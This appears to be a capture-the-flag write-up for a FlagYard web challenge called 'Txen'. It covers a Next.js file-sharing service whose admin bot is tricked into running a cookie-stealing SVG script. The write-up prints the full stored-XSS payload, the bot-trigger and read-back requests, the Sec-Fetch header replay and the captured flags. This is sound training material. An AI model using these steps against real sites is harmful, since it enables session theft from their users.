# Txen

## Category
Web (FlagYard, medium, 140 pts) — Next.js file-sharing service + admin "report" bot

## Summary
Txen is a file-sharing service with a **report an URL** feature that makes an **admin bot** visit
it; the bot holds `FLAG=FlagY{...}` in a cookie. Four properties combine:

1. **Uploads are served as attacker-controlled documents on the app origin** — `POST /api/upload`
   is unauthenticated, checks only the file-name extension, and `/uploads/<name>` serves the bytes
   back as `image/svg+xml` with **no CSP**, so an SVG's inline `<script>` executes in the bot's
   origin and `document.cookie` is readable.
2. **The report bot is a same-origin navigation primitive** — `/api/report` accepts only
   `http://localhost:5000/...`, which is exactly the app the bot trusts.
3. **File names are a global hex counter** (`c9587ee68ac8b25d4f267df00`, `…f01`, `…f02`, +1 per
   accepted upload) → anyone can predict and read files the **bot** wrote.
4. **The bot has no outbound internet** — any external request in the visited page crashes the
   report job (`/api/report` → `500 Internal server error`), so the classic Mixpanel-JSONP exfil
   is unavailable and the cookie must be exfiltrated **inward, through the app itself**.

**Flag (this instance): `FlagY{57a6619c40f47bc552a5479ec9dcb8ce}`** — other instances carry
`FlagY{acfc0e3c47b8975f006174cd5b1da1b4}` (public writeup), so the value was re-read live.

## Steps
1. **Recon.** `GET /` → Next.js "Txen" (no CSP on the app page). `POST /api/upload` (multipart
   `file`, extension-only check) → `{"filePath":"public/uploads/<name>.svg"}`. Two uploads in a row
   differ by exactly `+1` in the hex name → the name is a monotonic counter.
2. **The serving gate.** `GET /uploads/<name>` **without** browser fetch-metadata headers returns
   the Next.js shell (200, `text/html`, no file content); **with**
   `Sec-Fetch-Dest: document` / `Sec-Fetch-Mode: navigate` / `Sec-Fetch-Site: same-origin` it
   returns the raw file as `image/svg+xml` — and no CSP. A real headless bot always sends those
   headers, so the gate is irrelevant to it and trivially replayable by us.
3. **The payload** (uploaded as `txen_payload.svg`) — reads the bot's cookie and stores it back
   through the app's own upload endpoint:
   ```xml
   <svg xmlns="http://www.w3.org/2000/svg">
   <script>
   var d = document.cookie;
   var fd = new FormData();
   fd.append('file', new Blob([d], {type:'image/svg+xml'}), 'txensteal.svg');
   var x = new XMLHttpRequest();
   x.open('POST', '/api/upload', false);   // SYNCHRONOUS — the bot tears the page down
   x.send(fd);
   </script>
   </svg>
   ```
   Synchronous XHR is the point: an async `fetch()` is aborted when the bot closes the page, so the
   copied file never lands.
4. **Trigger the bot.** `POST /api/report {"url":"http://localhost:5000/uploads/<payload>.svg"}`
   → `200 {"message":"URL submitted successfully"}`. The bot navigates, runs the script, and its
   upload occupies the **next counter value**.
5. **Read it back** with the Sec-Fetch headers: `GET /uploads/<counter+1>.svg` →
   `FLAG=FlagY{57a6619c40f47bc552a5479ec9dcb8ce}` (44 bytes).

## Verification
* **Two full runs** (fresh payload, fresh counters each time) returned the identical flag:
  payload `…df02` → bot file `…df03`; payload `…df04` → bot file `…df05`.
* **Controls**:
  | check | result |
  |---|---|
  | never-created counters (`c+200`, `c+201`) | `404` Next.js error page, no flag — the bot file is a real artefact, not a catch-all |
  | bot's cookie file read **without** Sec-Fetch headers | `200` but the Next.js shell (2200 B `text/html`), flag absent — the gate is real |
  | same URL **with** Sec-Fetch headers | `200`, 44 B raw, `FLAG=FlagY{…}` |
  | egress probe: SVG with one external `<image href="https://example.com/…">` | `/api/report` → `500 {"message":"Internal server error"}` — the bot job crashed on the external request (no egress; no data left the instance) |
* The 500-on-external-request result also confirms the in-app exfil was *necessary* on this
  instance, not just convenient.

## Reproduce
```bash
cd FLAG_YARD/Txen
python3 recon_txen.py      http://k9604aecf05c10236c77fa7a2ed5271ec.playat.flagyard.com
python3 solve_txen_local.py http://<host>   # payload -> report -> read counter+1 -> flag
python3 verify_txen.py      http://<host>   # controls: missing counters, gate, egress probe
```
Public reference in `extracted/`: `fares_solve_txen.py` + `fares_Txen_Writeup.md` (same instance
family; its Mixpanel-JSONP variant is dead here because the bot has no egress).

## Techniques
`SvgUploadStoredXss` (no CSP, same origin) · `SameOriginBotNavigation` (localhost-only report) ·
`PredictableUploadCounterRead` (global hex counter ⇒ read other principals' files) ·
`InwardExfiltrationViaUploadEndpoint` (no egress: copy the secret back into the app) ·
`SyncXhrForHeadlessBots` (page teardown aborts async requests) · `FetchMetadataGateReplay`.

## Flag
FlagY{57a6619c40f47bc552a5479ec9dcb8ce}
